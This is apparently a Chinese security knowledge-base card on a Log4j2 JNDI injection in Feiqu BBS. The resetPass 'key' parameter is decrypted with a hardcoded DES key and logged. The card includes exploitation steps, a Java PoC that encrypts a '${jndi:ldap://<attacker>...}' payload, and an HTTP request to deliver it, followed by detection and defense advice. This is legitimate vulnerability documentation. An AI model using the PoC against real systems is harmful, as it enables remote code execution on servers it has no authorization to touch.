---
id: web-java-deserialization-jndi-feiqu-bbs-resetpass-des-key-log4j2
title: 飞趣BBS resetPass 硬编码 DES 密钥构造 Log4j2 JNDI 注入：key 解密为 username 进入 logger.error
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: feiqu-bbs-resetpass-des-key-log4j2-jndi
aliases:
- 飞趣BBS Log4j2
- resetPass JNDI 注入
- DESUtils cwd22
- 硬编码 DES 密钥构造 JNDI payload
- UserController resetPass
- 加密参数入口 Log4j2
tags:
- java
- log4j2
- jndi
- log4shell
- code-audit
- feiqu
- des
- hardcoded-key
- encrypted-parameter
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V830
  verified_at: '2026-11-15T21:10:37+08:00'
  notes: 已对照原文全文与21张图核对：resetPass(key,password,verifyCode) 中 verifyCode 与 session code 比较、DESUtils(secret=cwd22).decryptString(key) 得 info、info.split('~') 后 userInfo[1] 越界进入 catch 的 logger.error 拼接 username（图16/17/18/21）、JNDI-Injection-Exploit 与 POST /u/resetPass 弹计算器（图19/20）均与图文一致；图20 verifyCode=zj77p。已修正触发条件中'通过正常找回密码流程获取验证码'的推测表述为原文实际所见（原文未展示获取过程）。未验证点：未本地按 DES 逻辑复算 key（与原文生成脚本一致）、未复跑 JNDI 链；log4j-core 2.11.2 仅项目依赖，未 set-versions；frontmatter 无 sources/source_url。--force 的 dedup_review 成立：与 feiqu-cms-nickname-log4j2-jndi 同产品同 sink 但入口/加密参数/PoC 不同，属 append 场景；与通用 log4j2-login-rce 亦非同一入口。
---

## 一句话结论

飞趣 BBS 的 `UserController#resetPass` 会把请求参数 `key` 用硬编码密钥 `cwd22` 做 DES 解密，并把解密结果当作 `username` 拼进 `logger.error`；由于密钥写在源码里，攻击者可以用同一套 DES 逻辑把 `${jndi:ldap://...}` 加密成合法的 `key`，提交后触发 Log4j2（项目依赖 2.11.2）的 JNDI Lookup，实现远程类加载/RCE。

## 原理

- **加密参数不是安全边界**：`resetPass` 接收 `key`、`password`、`verifyCode` 三个参数；`key` 先经 `DESUtils.decryptString` 做 Base64 解码 + DES 解密，得到 `username`。加密密钥 `cwd22` 以常量写在创建 `DESUtils` 的代码里，攻击者可从源码或反编译产物中直接获得。
- **密钥派生方式可复现**：`DESUtils` 的构造逻辑是把字符串 `cwd22` 先做 Base64 编码，再取编码结果字节作为 `DESKeySpec` 的 8 字节 DES 密钥；`decryptString` 对入参先 Base64 解码，再按该密钥 DES 解密。攻击者用相同步骤对任意明文做 DES 加密 + Base64，即可生成服务端能成功解密的 `key`。
- **解密结果进入日志 sink**：`resetPass` 把解密得到的 `info` 按 `~` 拆分，`username = userInfo[0]`、`beginTime = userInfo[1]`；若 `userInfo[1]` 不存在或不是数字（把 JNDI payload 直接作为整个 `info` 即可触发数组越界/数字解析异常），异常会进入 catch，执行 `logger.error("resetPass 密码重置失败: " + username, e)`。此时 `username` 就是攻击者可控的 `${jndi:...}`，Log4j2 2.11.2 在格式化日志消息时会解析 `${...}` Lookup，`jndi` Lookup 会按攻击者指定的 LDAP/RMI 地址发起 JNDI 查询。
- **为什么无需真实账号**：触发点位于 `username` 解析/密码更新之前，恶意 `key` 解密后即可让 `userInfo[1]` 解析失败进入 catch 并写日志，不依赖目标账号是否存在或密码是否正确；案例提交后虽然因找不到 `userInfo[1]` 报错，但 JNDI 查询已经发生，计算器被弹出。
- **与普通 Log4j2 注入的区别**：入口参数是加密的，扫描器直接打明文 `${jndi:...}` 不会命中；必须先用目标硬编码密钥构造密文，属于代码审计发现的加密参数入口。
- **同项目其他组件**：项目还依赖 fastjson 1.2.28 和 commons-collections 3.2.1，但案例中 `JSON.parseObject` 的数据来自 Redis 且不可控，全项目唯一的 `readObject` 也没有外部调用点，均未打通；Log4j2 是实际可用的链。

## 触发条件

- 目标使用存在 JNDI Lookup 的 Log4j2 版本（案例项目依赖 log4j-core 2.11.2），且日志级别会记录 `logger.error`。
- `resetPass` 路由可从攻击者网络访问，且 `key` 参数可控；`verifyCode` 必须与目标 session 中保存的 `code` 一致（案例 POST 携带 `zj77p`，原文未展示该验证码的获取过程），`password` 可填任意值。
- 攻击者能从源码/反编译/泄露信息中获得硬编码 DES 密钥 `cwd22`（或通过已知明文/密文对还原）。
- 目标可向攻击者的 LDAP/RMI/DNS 服务发起出站请求；JDK 版本决定远程 codebase 是否可用，高版本需配合本地 gadget。
- 已获得授权；JNDI 利用工具与 payload 仅在授权环境使用。

## 利用步骤

1. **代码审计定位**：搜索 `DESUtils` 构造处与 `decryptString` 调用，确认密钥常量（`cwd22`）和调用链 `resetPass -> decryptString(key) -> username -> logger.error`。
2. **复现加密**：按 `DESUtils` 的相同派生方式构造 DES 密钥，对 `${jndi:ldap://<攻击机>:1389/<随机名>}` 做 DES 加密再 Base64，得到恶意 `key`。
3. **搭 JNDI 服务**：用 JNDI-Injection-Exploit 或自建 LDAP/RMI 服务，按目标 JDK 版本选择远程 codebase 或本地 gadget 载荷。
4. **发送请求**：向 `resetPass` 路由提交 `key=<恶意密文>`，`password` 填任意值，`verifyCode` 填与 session 一致的验证码；解密后的 `key` 直接作为整个 `info`（不含 `~` 或第二段非数字）使 `userInfo[1]` 解析失败，从而进入 catch 并记录 `username`。
5. **验证执行**：授权环境下用 `calc.exe`/`whoami` 等无害命令确认；若只有 DNS 回显，说明 Lookup 已触发但 RCE 受 JDK/出网限制。
6. **收尾**：记录请求、密文生成脚本、JNDI 回连与命令输出；测试后通知升级 Log4j2、移除硬编码密钥并轮换。

## PoC

```java
// 按目标 DESUtils 的逻辑生成恶意 key（Base64 工具用项目自带实现即可）
String keyStr = "cwd22";
String desKey = Base64.encode(keyStr.getBytes("UTF-8"));
DESKeySpec spec = new DESKeySpec(desKey.getBytes("UTF-8"));
SecretKey key = SecretKeyFactory.getInstance("DES").generateSecret(spec);
Cipher cipher = Cipher.getInstance("DES");
cipher.init(Cipher.ENCRYPT_MODE, key);
String payload = "${jndi:ldap://<attacker>:1389/<random>}";
String evilKey = Base64.encode(cipher.doFinal(payload.getBytes("UTF-8")));
System.out.println(evilKey);
```

```http
POST /u/resetPass HTTP/1.1
Host: target:8080
Content-Type: application/x-www-form-urlencoded

key=<Base64-DES-加密后的-jndi-payload>&password=Whatever1!&verifyCode=<与session-code一致的值>
```

```text
# 路由与参数名以目标实际代码为准；案例中解密后的 key 不含 ~，
# 因此 userInfo[1] 数组越界进入 catch，logger.error 拼接 username 触发 JNDI。
# verifyCode 必须与 session 中的 code 一致，需先走正常找回密码流程获取。
# 先看 DNSLOG/JNDI 回连，再验证命令执行。
```

## 变体与关联

- **同产品另一入口**：飞趣 CMS 注册昵称与个人主页昵称直接进入 `logger.info`，见 [[web-java-deserialization-jndi-feiqu-cms-nickname-log4j2-jndi]]；本卡是 `resetPass` 的加密 `key` 解密后进入 `logger.error`，触发条件与 PoC 不同，属于同 sink 的 append 场景。
- **通用 Log4j2 登录参数注入**：见 [[web-java-deserialization-jndi-log4j2-login-rce]]；本卡强调加密参数入口与硬编码 DES 密钥的可复现性。
- **加密参数入口复用目标密钥**：Fastjson 加密参数入口见 [[web-java-deser-fastjson-encrypted-param-aes-wrapper]]；思路相同，都是复用目标自带的加解密工具构造 payload。
- **失败尝试**：项目内 fastjson 1.2.28 的 `JSON.parseObject` 输入来自 Redis 且不可控；commons-collections 3.2.1 的 `readObject` 没有外部调用点，均未打通，不作为本卡步骤。
- **边界**：若目标改了硬编码密钥、对 username 做转义、升级 Log4j2 或禁用 JNDI Lookup，本链不成立；高版本 JDK 下远程 codebase 可能被禁，需要换本地 gadget。

## 检测与防御

- **升级与配置**：升级 Log4j2 到修复版本，设置 `log4j2.formatMsgNoLookups=true` 或移除 `JndiLookup` 类；排查所有依赖版本。
- **代码层**：不要把用户可控字符串拼进日志；对 `username`、`key` 等字段做白名单校验与转义；搜索 `logger.error/info` 中拼接外部输入的代码路径。
- **密钥管理**：移除硬编码 DES 密钥，改用密钥管理服务；对称加密不能作为身份认证边界，参数应配合 HMAC/签名与时间戳。
- **网络层**：限制应用服务器出站 LDAP/RMI/DNS，只允许必要域名；WAF 拦截 `${jndi:` 及其混淆形式，但不要把 WAF 作为唯一防线。
- **检测**：监控 `resetPass` 等接口的异常长 Base64 `key`、JNDI 出站连接、DNSLOG 域名解析与 Log4j2 Lookup 报错；对硬编码密钥做源码扫描。
